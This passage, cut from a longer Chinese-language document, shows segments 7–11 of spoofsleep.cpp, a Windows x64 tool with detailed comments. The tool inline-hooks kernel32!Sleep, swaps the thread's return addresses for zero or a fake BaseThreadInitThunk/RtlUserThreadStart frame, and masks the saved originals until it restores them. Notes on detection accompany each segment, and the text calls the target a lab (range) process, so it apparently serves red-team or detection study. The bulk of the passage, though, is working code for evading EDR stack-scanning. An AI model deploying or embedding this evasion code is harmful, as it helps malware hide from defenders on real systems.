                            GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                            reinterpret_cast<LPCSTR>(addr), &mod) || !mod) return false;
    char path[MAX_PATH] = {};
    if (!GetModuleFileNameA(mod, path, MAX_PATH)) return false;
    const char* slash = std::strrchr(path, '\\');
    moduleName = slash ? slash + 1 : path;
    for (auto& c : moduleName) if (c >= 'A' && c <= 'Z') c = static_cast<char>(c - 'A' + 'a');
    rva = static_cast<uint64_t>(addr - reinterpret_cast<uintptr_t>(mod));
    return true;
}
// isExecutableImageAddress 前置声明：在第 9 段定义，用于核对返回地址落在可执行 MEM_IMAGE 页。
static bool isExecutableImageAddress(uint64_t addr);
// findReturnPointInFunction：解析函数 .pdata 与 UNWIND_INFO，在函数体内扫描 E8 rel32 直接 call，
// 取 call 下一条指令地址作为合法返回点；找不到时回退 BeginAddress + SizeOfProlog。
// 输入导出函数入口 fnAddr，输出 retAddr 与模块+RVA 描述 desc；失败返回 false。
static bool findReturnPointInFunction(uintptr_t fnAddr, uint64_t& retAddr, std::string& desc) {
    DWORD64 imageBase = 0;
    PRUNTIME_FUNCTION rf = RtlLookupFunctionEntry(static_cast<DWORD64>(fnAddr), &imageBase, nullptr);
    if (!rf || !imageBase || rf->BeginAddress >= rf->EndAddress ||
        rf->EndAddress > 0x7FFFFFFFu || rf->UnwindData > 0x7FFFFFFFu) return false;
    const BYTE* img = reinterpret_cast<const BYTE*>(static_cast<uintptr_t>(imageBase));
    // UNWIND_INFO 第 1 字节低 3 位为 Version，第 2 字节为 SizeOfProlog；只读取所需字段。
    const BYTE* ui = img + rf->UnwindData;
    BYTE version = static_cast<BYTE>(ui[0] & 0x07);
    BYTE prologSize = ui[1];
    if (version < 1 || version > 2) return false;
    uint32_t start = rf->BeginAddress + prologSize;  // 跳过 prolog，避免把 prolog 内 call 当返回点
    if (start < rf->BeginAddress || start >= rf->EndAddress) start = rf->BeginAddress;
    uint64_t chosen = 0;
    // 扫描函数体中的直接近调用 E8 rel32；目标仍落在同一函数内才视为内部调用点。
    for (uint32_t rva = start; rva + 5 <= rf->EndAddress; ++rva) {
        if (img[rva] != 0xE8) continue;
        int32_t rel = 0;
        std::memcpy(&rel, img + rva + 1, 4);
        int64_t target = static_cast<int64_t>(rva) + 5 + rel;
        if (target >= rf->BeginAddress && target < rf->EndAddress) {
            chosen = imageBase + static_cast<uint64_t>(rva) + 5;
            break;
        }
    }
    if (!chosen) chosen = imageBase + start;  // 无合适 E8 时回退到 prolog 末尾，仍在函数体内
    if (!chosen || !isExecutableImageAddress(chosen)) return false;
    retAddr = chosen;
    std::string modName;
    uint64_t rva = 0;
    if (!describeAddress(static_cast<uintptr_t>(chosen), modName, rva)) return false;
    char buf[160];
    std::snprintf(buf, sizeof(buf), "%s+0x%llx", modName.c_str(), static_cast<unsigned long long>(rva));
    desc = buf;
    return true;
}
// resolveFakeTarget：按 <FAKE_RET_ADDR> 取值填充 FakeMode、绝对地址 addr 与可读描述 desc；
// zero 写 0；auto 运行时解析 BTI/UTS 返回点；0xHEX 校验系统模块函数体；任一失败抛 E_VERIFY/E_ARG。
static void resolveFakeTarget(const std::string& spec, FakeMode& mode, uint64_t& addr, std::string& desc) {
    if (spec == "zero") {
        mode = FakeMode::Zero; addr = 0; desc = "zero";
        return;
    }
    if (spec == "auto") {
        // 候选顺序：优先 kernel32!BaseThreadInitThunk，其次 kernelbase 同名实现，最后 ntdll!RtlUserThreadStart。
        struct Candidate { const wchar_t* module; const char* exportName; };
        const Candidate candidates[] = {
            {L"kernel32.dll", "BaseThreadInitThunk"},
            {L"kernelbase.dll", "BaseThreadInitThunk"},
            {L"ntdll.dll", "RtlUserThreadStart"},
        };
        for (const auto& c : candidates) {
            HMODULE mod = GetModuleHandleW(c.module);
            if (!mod || !isSystem32Module(mod)) continue;
            FARPROC p = GetProcAddress(mod, c.exportName);
            if (!p) continue;
            uint64_t ret = 0;
            std::string d;
            if (findReturnPointInFunction(reinterpret_cast<uintptr_t>(p), ret, d)) {
                mode = FakeMode::Resolved; addr = ret; desc = d;
                return;
            }
        }
        throw CardError(3, "E_VERIFY", "cannot resolve BaseThreadInitThunk/RtlUserThreadStart return point");
    }
    // 显式 0xHEX：先做格式解析，再校验落在可执行映像、有 .pdata 函数体与系统模块。
    uint64_t v = 0;
    if (!parseHexU64(spec.c_str(), v))
        throw CardError(1, "E_ARG", "fake_ret_addr is not a valid hex address");
    if (v == 0) {  // 0x0 等价于 zero 截断模式
        mode = FakeMode::Zero; addr = 0; desc = "zero";
        return;
    }
    if (!isExecutableImageAddress(v))
        throw CardError(3, "E_VERIFY", "explicit fake_ret_addr not in executable image");
    DWORD64 imgBase = 0;
    PRUNTIME_FUNCTION rf = RtlLookupFunctionEntry(v, &imgBase, nullptr);
    if (!rf) throw CardError(3, "E_VERIFY", "explicit fake_ret_addr has no .pdata function entry");
    HMODULE owner = nullptr;
    if (!GetModuleHandleExA(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS |
                            GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                            reinterpret_cast<LPCSTR>(static_cast<uintptr_t>(v)), &owner) ||
        !owner || !isSystem32Module(owner))
        throw CardError(3, "E_VERIFY", "explicit fake_ret_addr not in System32 module");
    std::string modName;
    uint64_t rva = 0;
    if (!describeAddress(static_cast<uintptr_t>(v), modName, rva))
        throw CardError(3, "E_VERIFY", "cannot describe fake_ret_addr");
    if (modName != "kernel32.dll" && modName != "kernelbase.dll" && modName != "ntdll.dll")
        throw CardError(3, "E_VERIFY", "explicit fake_ret_addr must be in kernel32/kernelbase/ntdll");
    mode = FakeMode::Explicit;
    addr = v;
    char buf[160];
    std::snprintf(buf, sizeof(buf), "%s+0x%llx", modName.c_str(), static_cast<unsigned long long>(rva));
    desc = buf;
}
// resolveNtdllFunctions：从 System32 的 ntdll.dll 解析未挂钩的 NtDelayExecution 与 RtlRestoreContext；
// 任一缺失抛 E_VERIFY（退出 3）。这两个导出在 hook 安装前完成解析，回调内可直接使用。
static void resolveNtdllFunctions() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll || !isSystem32Module(ntdll))
        throw CardError(3, "E_VERIFY", "ntdll.dll not loaded from System32");
    g_pfnNtDelay = reinterpret_cast<PFN_NT_DELAY>(GetProcAddress(ntdll, "NtDelayExecution"));
    g_pfnRtlRestore = reinterpret_cast<PFN_RTL_RESTORE>(GetProcAddress(ntdll, "RtlRestoreContext"));
    if (!g_pfnNtDelay || !g_pfnRtlRestore)
        throw CardError(3, "E_VERIFY", "NtDelayExecution or RtlRestoreContext export missing");
}
// resolveSleepTarget：解析 Sleep 实际入口并核对属主模块在 System32 的 kernel32/kernelbase；
// 返回可 hook 地址；失败抛 E_VERIFY（不写任何系统页）。
static PVOID resolveSleepTarget() {
    HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
    if (!k32 || !isSystem32Module(k32))
        throw CardError(3, "E_VERIFY", "kernel32.dll not loaded from System32");
    FARPROC p = GetProcAddress(k32, "Sleep");
    if (!p) throw CardError(3, "E_VERIFY", "kernel32!Sleep export missing");
    HMODULE owner = nullptr;
    if (!GetModuleHandleExA(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS |
                            GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                            reinterpret_cast<LPCSTR>(p), &owner) || !owner || !isSystem32Module(owner))
        throw CardError(3, "E_VERIFY", "Sleep target not in System32 module");
    std::string modName;
    uint64_t rva = 0;
    if (!describeAddress(reinterpret_cast<uintptr_t>(p), modName, rva))
        throw CardError(3, "E_VERIFY", "cannot describe Sleep target");
    if (modName != "kernel32.dll" && modName != "kernelbase.dll")
        throw CardError(3, "E_VERIFY", "Sleep target outside kernel32/kernelbase");
    return reinterpret_cast<PVOID>(p);
}
```

条件：见卡头前提；本段另需 `kernel32.dll`/`kernelbase.dll`/`ntdll.dll` 已加载自 System32，且目标导出及 `.pdata`/`UNWIND_INFO` 可读；`auto` 模式所需系统函数体必须含可解析展开信息。
检测/噪声：`GetModuleHandle`/`GetProcAddress`/`RtlLookupFunctionEntry`/`VirtualQuery` 只读查询模块与映像元数据，不产生线程、文件写入或网络事件；`fake.target`/`hook.resolve` 为本程序自产日志，只含模块短名与 RVA。

### 8. spoofsleep.cpp 第 8/13 段：Sleep inline hook 安装与卸载

本段实现 13 字节绝对跳转桩的构造与 `Sleep` 入口的安装/卸载：`buildHookStub` 生成 `mov r10, imm64; jmp r10`；`installSleepHook` 先用 `VirtualProtect` 把目标页改为 `PAGE_EXECUTE_READWRITE`，保存原始 13 字节并写入跳转，调用 `FlushInstructionCache` 后恢复原保护；`removeSleepHook` 按原保护还原字节并逐字节核对，失败只记 WARN 不抛异常。`VirtualProtect` 被拒按 `E_PERM`（退出 4）归类，其他失败按 `E_INTERNAL`（退出 2）。

```cpp
// spoofsleep.cpp 第 8/13 段：Sleep inline hook 安装与卸载
// buildHookStub：构造 x64 绝对跳转 `49 BA <imm64> 41 FF E2`（mov r10, imm64; jmp r10），
// 共 13 字节；只改写易失 r10，保留 rcx 的原 Sleep 毫秒参数。输入目标回调地址，输出 out。
static void buildHookStub(PVOID target, BYTE out[kHookSize]) {
    uint64_t addr = reinterpret_cast<uint64_t>(target);
    std::memset(out, 0, kHookSize);
    out[0] = 0x49;  // REX.WB
    out[1] = 0xBA;  // mov r10, imm64
    std::memcpy(out + 2, &addr, 8);  // 64 位目标地址（小端）
    out[10] = 0x41;  // REX.B
    out[11] = 0xFF;  // jmp r/m64
    out[12] = 0xE2;  // jmp r10
}
// installSleepHook：把 target（kernel32/kernelbase!Sleep）入口替换为跳往 hookFn 的 13 字节桩。
// 失败分支：已安装或权限/保护恢复失败时抛 CardError（E_PERM=4 或 E_INTERNAL=2），不保留半安装状态。
static void installSleepHook(PVOID target, PVOID hookFn) {
    if (g_hookInstalled) throw CardError(3, "E_VERIFY", "Sleep hook already installed");
    BYTE stub[kHookSize] = {};
    buildHookStub(hookFn, stub);  // 先构造跳转字节，避免在改保护后再分配或构造
    DWORD oldProt = 0;
    // 将代码页临时改 RWX；该操作会在 MEM_IMAGE 内产生私有修改页。
    if (!VirtualProtect(target, kHookSize, PAGE_EXECUTE_READWRITE, &oldProt)) {
        DWORD e = GetLastError();
        if (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS)
            throw CardError(4, "E_PERM", "VirtualProtect(Sleep->RWX) denied: " + winErr(e));
        throw CardError(2, "E_INTERNAL", "VirtualProtect(Sleep->RWX) failed: " + winErr(e));
    }
    std::memcpy(g_sleepOriginal, target, kHookSize);  // 保存原始 13 字节供卸载还原
    std::memcpy(target, stub, kHookSize);             // 写入绝对跳转桩
    FlushInstructionCache(GetCurrentProcess(), target, kHookSize);  // 使新指令对当前进程立即生效
    DWORD tmp = 0;
    if (!VirtualProtect(target, kHookSize, oldProt, &tmp)) {
        DWORD e = GetLastError();
        // 恢复页保护失败：立即回滚原始字节，避免留下 RWX 代码页与未知状态的 hook
        DWORD tmp2 = 0;
        VirtualProtect(target, kHookSize, PAGE_EXECUTE_READWRITE, &tmp2);
        std::memcpy(target, g_sleepOriginal, kHookSize);
        FlushInstructionCache(GetCurrentProcess(), target, kHookSize);
        VirtualProtect(target, kHookSize, oldProt, &tmp2);
        throw CardError(2, "E_INTERNAL", "VirtualProtect(Sleep->restore) failed: " + winErr(e));
    }
    g_sleepTarget = target;
    g_sleepOldProtect = oldProt;
    g_hookInstalled = true;
    std::string modName;
    uint64_t rva = 0;
    if (!describeAddress(reinterpret_cast<uintptr_t>(target), modName, rva)) modName = "unknown";
    char msg[192];
    std::snprintf(msg, sizeof(msg),
                  "Sleep inline hook installed: module=%s rva=0x%llx hook=mov-r10-jmp (13 bytes)",
                  modName.c_str(), static_cast<unsigned long long>(rva));
    emitLog(1, "INFO", "hook.installed", 0, msg, nullptr, kHookSize);
}
// removeSleepHook：恢复 Sleep 原始字节、刷新指令缓存并还原页保护，逐字节核对后清安装标记。
// 返回 true 表示字节与保护均恢复；失败只写 WARN 日志并返回 false，不抛异常（供清理与守卫调用）。
static bool removeSleepHook() {
    if (!g_hookInstalled || !g_sleepTarget) return true;
    DWORD tmp = 0;
    if (!VirtualProtect(g_sleepTarget, kHookSize, PAGE_EXECUTE_READWRITE, &tmp)) {
        emitLog(2, "WARN", "hook.remove", 2, "VirtualProtect(Sleep) failed during unhook",
                winErr(GetLastError()).c_str());
        return false;  // 保留 g_hookInstalled，便于上层知道 hook 可能仍在
    }
    std::memcpy(g_sleepTarget, g_sleepOriginal, kHookSize);  // 写回原始字节
    FlushInstructionCache(GetCurrentProcess(), g_sleepTarget, kHookSize);
    DWORD tmp2 = 0;
    BOOL protOk = VirtualProtect(g_sleepTarget, kHookSize, g_sleepOldProtect, &tmp2);
    DWORD protErr = protOk ? 0 : GetLastError();
    bool bytesOk = std::memcmp(g_sleepTarget, g_sleepOriginal, kHookSize) == 0;  // 核对还原结果
    g_hookInstalled = false;
    g_sleepTarget = nullptr;
    if (!bytesOk) {
        emitLog(2, "WARN", "hook.removed", 3, "Sleep original bytes verification failed",
                "E_VERIFY: byte mismatch after unhook");
    } else if (!protOk) {
        emitLog(2, "WARN", "hook.removed", 2, "Sleep bytes restored but protection restore failed",
                winErr(protErr).c_str());
    } else {
        emitLog(1, "INFO", "hook.removed", 0,
                "Sleep original bytes restored and protection reverted", nullptr, kHookSize);
    }
    return bytesOk && protOk != FALSE;
}
```

条件：见卡头前提；本段另需 `Sleep` 目标页允许 `VirtualProtect` 为 `PAGE_EXECUTE_READWRITE` 且为可执行映像页；卸载前工作线程须已结束对 `Sleep` 的调用。
检测/噪声：`VirtualProtect` 产生页保护翻转（`RX→RWX→RX`），在 `kernel32`/`kernelbase` 映像内留下 `MEM_PRIVATE` 修改页；入口字节变为 `49 BA <8 字节地址> 41 FF E2`，可被内存扫描器、PE 映像与磁盘比对、EDR 用户态钩子检测捕获；`hook.installed`/`hook.removed` 为本程序自产日志，不含绝对地址。

### 9. spoofsleep.cpp 第 9/13 段：栈页校验、返回地址槽定位与伪帧终止槽

本段实现栈写入前的只读校验：`isExecutableImageAddress` 核对返回地址落在可执行 `MEM_IMAGE` 页；`checkStackRange` 按页确认 `MEM_COMMIT`/`MEM_PRIVATE` 与可读写属性并拒绝保护页/只读页；`locateReturnSlots` 检查捕获的 `RSP`/`RBP` 位于栈界、`slot0 == RBP + 8`、`_ReturnAddress` 与槽内容一致，并用 `RtlVirtualUnwind` 复算一帧核对；`computeFakeTerminationSlot` 在本地清零假栈上展开伪帧，求得需写 0 的终止槽。所有失败在写槽前以 `E_VERIFY` 抛出。

```cpp
// spoofsleep.cpp 第 9/13 段：栈页校验、返回地址槽定位与伪帧终止槽
// protectionBase：剥离 PAGE_GUARD/PAGE_NOCACHE 等修饰位，返回基础保护值；PAGE_GUARD 直接判不可访问。
static bool protectionBase(DWORD protect, DWORD& base) {
    if (protect & PAGE_GUARD) return false;
    base = protect & 0xFF;
    return true;
}
// isReadableProtect：判断保护位是否允许读取（NOACCESS 与保护页之外均可读）。
static bool isReadableProtect(DWORD protect) {
    DWORD base = 0;
    if (!protectionBase(protect, base)) return false;
    return base != PAGE_NOACCESS;
}
// isWritableProtect：判断保护位是否允许写入（RW/WRITECOPY/EXECUTE_RW/EXECUTE_WRITECOPY）。
static bool isWritableProtect(DWORD protect) {
    DWORD base = 0;
    if (!protectionBase(protect, base)) return false;
    return base == PAGE_READWRITE || base == PAGE_WRITECOPY ||
           base == PAGE_EXECUTE_READWRITE || base == PAGE_EXECUTE_WRITECOPY;
}
// isExecutableImageAddress：核对地址指向已提交、可执行且类型为 MEM_IMAGE 的映像页；
// 返回 false 表示空地址、非映像（含私有可执行页）、不可执行或保护页。
static bool isExecutableImageAddress(uint64_t addr) {
    if (!addr) return false;
    MEMORY_BASIC_INFORMATION mbi{};
    if (VirtualQuery(reinterpret_cast<LPCVOID>(static_cast<uintptr_t>(addr)), &mbi, sizeof(mbi)) != sizeof(mbi))
        return false;
    if (mbi.State != MEM_COMMIT || mbi.Type != MEM_IMAGE) return false;
    DWORD base = 0;
    if (!protectionBase(mbi.Protect, base)) return false;
    return base == PAGE_EXECUTE || base == PAGE_EXECUTE_READ ||
           base == PAGE_EXECUTE_READWRITE || base == PAGE_EXECUTE_WRITECOPY;
}
// checkStackRange：按页核对 [addr, addr+len) 全部位于当前线程栈界内且为已提交 MEM_PRIVATE 页；
// needWrite=true 要求可写，false 只要求可读。覆盖只读栈页、保护页、未提交页与跨页槽。
static bool checkStackRange(uintptr_t addr, size_t len, bool needWrite, const char* what) {
    (void)what;
    if (!len || addr + len < addr) return false;  // 长度为零或地址回绕
    if (g_stackHi <= g_stackLo || addr < g_stackLo || addr + len > g_stackHi) return false;
    uintptr_t cur = addr;
    uintptr_t end = addr + len;
    while (cur < end) {
        MEMORY_BASIC_INFORMATION mbi{};
        if (VirtualQuery(reinterpret_cast<LPCVOID>(cur), &mbi, sizeof(mbi)) != sizeof(mbi)) return false;
        if (mbi.State != MEM_COMMIT || mbi.Type != MEM_PRIVATE) return false;  // 只允许私有已提交栈页
        if (needWrite ? !isWritableProtect(mbi.Protect) : !isReadableProtect(mbi.Protect)) return false;
        uintptr_t regionEnd = reinterpret_cast<uintptr_t>(mbi.BaseAddress) + mbi.RegionSize;
        if (regionEnd <= cur) return false;  // 防止异常区域大小导致死循环
        cur = (end < regionEnd) ? end : regionEnd;  // 前进到本区域末尾或目标末尾
    }
    return true;
}
// locateReturnSlots：定位当前线程返回地址槽并校验帧指针链与展开一致性。
// 输入 ctx（RtlCaptureContext 结果）、ownSlot（_AddressOfReturnAddress）、ownRet（_ReturnAddress）、
// depth（1..4）；输出 slots[] 与 count。任一校验失败在写槽前抛 E_VERIFY/E_INTERNAL。
static void locateReturnSlots(PCONTEXT ctx, uintptr_t ownSlot, uintptr_t ownRet,
                              DWORD depth, uintptr_t* slots, DWORD& count) {
    if (!ctx || depth < 1 || depth > kMaxSpoofDepth)
        throw CardError(3, "E_VERIFY", "invalid spoof_depth");
    ULONG_PTR lo = 0, hi = 0;
    if (!GetCurrentThreadStackLimits(&lo, &hi) || hi <= lo)
        throw CardError(2, "E_INTERNAL", "GetCurrentThreadStackLimits failed");
    g_stackLo = lo;
    g_stackHi = hi;
    uintptr_t rbp = static_cast<uintptr_t>(ctx->Rbp);
    uintptr_t rsp = static_cast<uintptr_t>(ctx->Rsp);
    // 栈向低地址增长：RBP/RSP 必须在 [lo, hi) 内且 8 字节对齐
    if (rbp < lo || rbp >= hi || rsp < lo || rsp >= hi || (rbp & 7) || (rsp & 7))
        throw CardError(3, "E_VERIFY", "RSP/RBP outside stack or unaligned");
    // /Od /Oy- 下 RBP 是帧基址，本帧返回地址槽 = RBP + 8；/O2 省略帧指针时在此失败
    if (ownSlot != rbp + 8)
        throw CardError(3, "E_VERIFY", "frame pointer missing or RBP is not frame base (build with /Od /Oy-)");
    if (!checkStackRange(ownSlot, 8, true, "current return slot"))
        throw CardError(3, "E_VERIFY", "return address slot not in writable committed stack page");
    if (*reinterpret_cast<uintptr_t*>(ownSlot) != ownRet)
        throw CardError(3, "E_VERIFY", "_ReturnAddress disagrees with frame pointer slot");
    // 用系统 RtlVirtualUnwind 对捕获 Rip 展开一帧，核对输出 RSP/RIP 与帧指针槽一致
    DWORD64 imgBase = 0;
    PRUNTIME_FUNCTION rf = RtlLookupFunctionEntry(ctx->Rip, &imgBase, nullptr);
    if (!rf) throw CardError(3, "E_VERIFY", "no .pdata entry for captured frame");
    CONTEXT tmp = *ctx;
    PVOID handlerData = nullptr;
    DWORD64 establisher = 0;
    RtlVirtualUnwind(0, imgBase, ctx->Rip, rf, &tmp, &handlerData, &establisher, nullptr);
    if (tmp.Rsp != ownSlot + 8 || tmp.Rip != ownRet)
        throw CardError(3, "E_VERIFY", "RtlVirtualUnwind disagrees with frame pointer slot");
    slots[0] = ownSlot;
    count = 1;
    uintptr_t frame = rbp;
    // depth>1 时沿 [RBP] 保存的上层 RBP 上溯，校验单调、对齐、页可写且返回地址在映像内
    for (DWORD i = 1; i < depth; ++i) {
        if (!checkStackRange(frame, 8, false, "frame pointer"))
            throw CardError(3, "E_VERIFY", "frame pointer chain unreadable");
        uintptr_t prev = *reinterpret_cast<uintptr_t*>(frame);
        if (prev <= frame || prev >= hi || (prev & 7))
            throw CardError(3, "E_VERIFY", "frame pointer chain invalid or non-monotonic");
        if (!checkStackRange(prev, 16, true, "parent frame"))
            throw CardError(3, "E_VERIFY", "parent frame return slot not writable stack");
        uintptr_t slot = prev + 8;  // 上层帧返回地址槽 = 上层 RBP + 8
        uintptr_t ret = *reinterpret_cast<uintptr_t*>(slot);
        if (!isExecutableImageAddress(ret))
            throw CardError(3, "E_VERIFY", "parent return address not in executable image");
        slots[count++] = slot;
        frame = prev;
    }
}
// computeFakeTerminationSlot：在本地假栈缓冲上对 fakeAddr 调用 RtlVirtualUnwind，计算伪帧展开后
// 下一条返回地址槽相对 slot0 的偏移，输出 termSlot；失败（非函数体、偏移异常、槽不可写）返回 false。
static bool computeFakeTerminationSlot(uint64_t fakeAddr, uintptr_t slot0, uintptr_t& termSlot) {
    DWORD64 imgBase = 0;
    PRUNTIME_FUNCTION rf = RtlLookupFunctionEntry(fakeAddr, &imgBase, nullptr);
    if (!rf) return false;
    alignas(16) uint64_t dummy[64] = {};  // 512 字节清零假栈，足够展开常见系统入口帧
    uintptr_t fakeRsp = reinterpret_cast<uintptr_t>(&dummy[8]);  // 对应伪帧当前 RSP = slot0 + 8
    CONTEXT t{};
    t.Rip = fakeAddr;
    t.Rsp = static_cast<DWORD64>(fakeRsp);
    PVOID handlerData = nullptr;
    DWORD64 establisher = 0;
    RtlVirtualUnwind(0, imgBase, fakeAddr, rf, &t, &handlerData, &establisher, nullptr);
    if (t.Rsp <= static_cast<DWORD64>(fakeRsp)) return false;
    uint64_t delta = t.Rsp - static_cast<DWORD64>(fakeRsp);  // 展开后调用者 RSP 相对假栈基址的偏移
    if (delta < 8 || delta > 512) return false;              // 拒绝异常大的帧或零偏移
    // 下一条返回地址槽 = fakeRsp + delta - 8，而 fakeRsp 对应实际 slot0 + 8，故实际槽 = slot0 + delta
    termSlot = slot0 + static_cast<uintptr_t>(delta);
    return checkStackRange(termSlot, 8, true, "fake termination slot");
}
```

条件：见卡头前提；本段另需当前线程栈页为 `MEM_COMMIT`/`MEM_PRIVATE` 且可写，`/Od /Oy-` 保留 `RBP` 帧指针；`spoof_depth>1` 还要求上层每帧沿 `RBP` 链可读并满足单调性；伪帧目标须有 `.pdata` 且展开帧大小不超过 512 字节。
检测/噪声：`VirtualQuery`/`RtlLookupFunctionEntry`/`RtlVirtualUnwind` 均为只读查询；本段在任何失败分支都不写栈槽；成功时仅产生本程序自产日志（由第 11 段输出），无独立系统遥测。

### 10. spoofsleep.cpp 第 10/13 段：运行时密钥、加密保存与逆序恢复

本段实现原始返回地址的混淆保存与逆序恢复：`splitMix64`/`mixValue` 从 `GetTickCount64`、PID、TID 与全局地址派生的种子生成每个槽的异或掩码，`sealAddress` 写入 `cipher` 与校验 `tag`，`unsealAddress` 重算掩码与标签后还原原值，`clearSealedBuffer` 清零缓冲；`restoreReturnSlots` 从最高索引向 0 逆序解密写回，用 `InterlockedExchange64` 读回当前值并与写入的伪值核对，任一标签不符返回 false，由回调兜底终止自有进程。该掩码仅为演示混淆，不是密码学保护。

```cpp
// spoofsleep.cpp 第 10/13 段：运行时密钥、加密保存与逆序恢复
// splitMix64：对 64 位状态做一次 SplitMix64 混合并推进状态；用于从运行时易变值派生每槽掩码。
static uint64_t splitMix64(uint64_t& x) {
    uint64_t z = (x += 0x9E3779B97F4A7C15ULL);  // 黄金比例常数推进状态
    z = (z ^ (z >> 30)) * 0xBF58476D1CE4E5B9ULL;  // 第一轮移位乘法
    z = (z ^ (z >> 27)) * 0x94D049BB133111EBULL;  // 第二轮移位乘法
    return z ^ (z >> 31);                          // 最终移位异或输出
}
// mixValue：以输入为种子取一个 SplitMix64 输出；不保留可变状态，便于 seal/unseal 独立重算。
static uint64_t mixValue(uint64_t seed) {
    uint64_t state = seed;
    return splitMix64(state);
}
// deriveRuntimeKey：用 GetTickCount64、PID、TID 与全局地址混合生成运行时会话种子；
// 无硬编码密钥，不是密码学安全随机数，仅用于避免缓冲中的明文直接可读。
static void deriveRuntimeKey() {
    uint64_t s = static_cast<uint64_t>(GetTickCount64()) ^
                 (static_cast<uint64_t>(GetCurrentProcessId()) << 21) ^
                 (static_cast<uint64_t>(GetCurrentThreadId()) << 41) ^
                 reinterpret_cast<uint64_t>(&g_keySeed);
    uint64_t a = splitMix64(s);
    uint64_t b = splitMix64(s);
    g_keySeed = (a ^ b) | 1ULL;  // 保证非零
}
// sealAddress：把第 idx 个槽的原始 8 字节值加密写入 g_sealed[idx]；
// 输入槽序号、槽地址与明文值，无返回值；序号越界抛 E_VERIFY（调用方在校验阶段已限长）。
static void sealAddress(uint32_t idx, uintptr_t slot, uint64_t value) {
    if (idx >= kMaxSealedSlots) throw CardError(3, "E_VERIFY", "sealed slot index out of range");
    // 掩码同时绑定会话密钥、槽地址与槽序号，使不同运行、不同槽位得到不同掩码
    uint64_t mask = mixValue(g_keySeed ^ static_cast<uint64_t>(slot) ^
                             (0x9E3779B97F4A7C15ULL * static_cast<uint64_t>(idx + 1)));
    uint64_t cipher = value ^ mask;
    uint64_t tag = mixValue(cipher ^ g_keySeed ^ (static_cast<uint64_t>(idx) << 32));
    g_sealed[idx].slot = slot;
    g_sealed[idx].cipher = cipher;
    g_sealed[idx].tag = tag;
    g_sealed[idx].used = true;
}
// unsealAddress：校验并解密第 idx 个槽，输出原值；未使用、序号越界或标签不符返回 false。
static bool unsealAddress(uint32_t idx, uint64_t& out) {
    if (idx >= kMaxSealedSlots || !g_sealed[idx].used) return false;
    uintptr_t slot = g_sealed[idx].slot;
    uint64_t cipher = g_sealed[idx].cipher;
    uint64_t mask = mixValue(g_keySeed ^ static_cast<uint64_t>(slot) ^
                             (0x9E3779B97F4A7C15ULL * static_cast<uint64_t>(idx + 1)));
    uint64_t expectTag = mixValue(cipher ^ g_keySeed ^ (static_cast<uint64_t>(idx) << 32));
    if (expectTag != g_sealed[idx].tag) return false;  // 缓冲被改写或密钥不一致
    out = cipher ^ mask;
    return true;
}
// clearSealedBuffer：清零全部密封记录、写入值记录与计数；用于失败回退与正常收尾，避免明文/密文残留。
static void clearSealedBuffer() {
    SecureZeroMemory(g_sealed, sizeof(g_sealed));
    SecureZeroMemory(g_writtenValues, sizeof(g_writtenValues));
    InterlockedExchange(&g_sealedCount, 0);
    InterlockedExchange(&g_writtenCount, 0);
}
// restoreReturnSlots：按最高索引到 0 逆序解密并写回返回地址槽；输入输出 mismatches 记录读回旧值
// 与写入伪值不一致的次数。任一条目标签/使用标记损坏返回 false（调用方须终止自有进程）。
static bool restoreReturnSlots(uint32_t& mismatches) {
    LONG count = InterlockedCompareExchange(&g_sealedCount, 0, 0);
    for (LONG i = count - 1; i >= 0; --i) {
        if (i >= static_cast<LONG>(kMaxSealedSlots) || !g_sealed[i].used) return false;
        uint64_t orig = 0;
        if (!unsealAddress(static_cast<uint32_t>(i), orig)) return false;  // 标签不符，不能写回
        // 读回当前槽值应为本次写入的伪值（0 或 fake 地址）；不一致说明槽被外部修改
        LONG64 old = InterlockedExchange64(reinterpret_cast<volatile LONG64*>(g_sealed[i].slot),
                                           static_cast<LONG64>(orig));
        if (static_cast<uint64_t>(old) != g_writtenValues[i]) ++mismatches;
        g_sealed[i].cipher = 0;
        g_sealed[i].tag = 0;
        g_sealed[i].used = false;
    }
    MemoryBarrier();  // 所有返回地址写到内存后再恢复寄存器
    InterlockedExchange(&g_sealedCount, 0);
    SecureZeroMemory(g_writtenValues, sizeof(g_writtenValues));
    return true;
}
```

条件：见卡头前提；本段只在 `RtlCaptureContext` 成功且 `sealAddress` 被调用后使用；`g_keySeed` 由正式流程在安装 hook 前派生，`--selftest` 不写入任何槽；运行期间不持久化密钥与密文。
检测/噪声：该段是纯用户态内存计算，不调用系统 API 写入；不会单独产生遥测；密文/标签保存在本模块静态区，睡眠窗口内若检测方读取本进程内存可见静态缓冲随运行变化，但该混淆不构成密码学保护。

### 11. spoofsleep.cpp 第 11/13 段：Hook 回调 HookedSleep（保存上下文、替换与逆序恢复）

本段是整卡核心：`doDelay` 用未挂钩的 `NtDelayExecution` 完成等待并记录耗时；`failInHook` 在校验失败时记录短码与错误文本；`HookedSleep` 先判断目标线程/武装/重入，调用 `RtlCaptureContext` 保存上下文，经 `g_resumePhase` 识别 `RtlRestoreContext` 恢复后的返回点；随后定位返回地址槽、为伪帧追加终止槽、加密保存原始值，写入「首槽 0/伪返回地址、其余槽 0」，再进入 `NtDelayExecution` 等待。唤醒后逆序恢复所有返回地址、核对旧值、写回日志，最后设 `g_resumePhase=1` 并 `RtlRestoreContext` 恢复寄存器返回原调用者。恢复标签损坏时记 `restore.fail` 并终止自有靶场进程。

```cpp
// spoofsleep.cpp 第 11/13 段：Hook 回调 HookedSleep（保存上下文、替换与逆序恢复）
// NOINLINE：禁止编译器内联回调，保证 inline hook 跳转目标具有稳定函数入口地址。
#define NOINLINE __declspec(noinline)
// doDelay：以未挂钩的 ntdll!NtDelayExecution(FALSE, relative interval) 完成等待；
// 输入毫秒数（0 表示零间隔让出时间片），可选输出实际耗时毫秒；返回 NTSTATUS。
static LONG doDelay(DWORD ms, ULONGLONG* elapsedMs = nullptr) {
    if (!g_pfnNtDelay) return static_cast<LONG>(0xC0000001L);  // 未解析导出：返回未成功状态
    ULONGLONG start = GetTickCount64();
    LARGE_INTEGER interval{};
    if (ms == 0) {
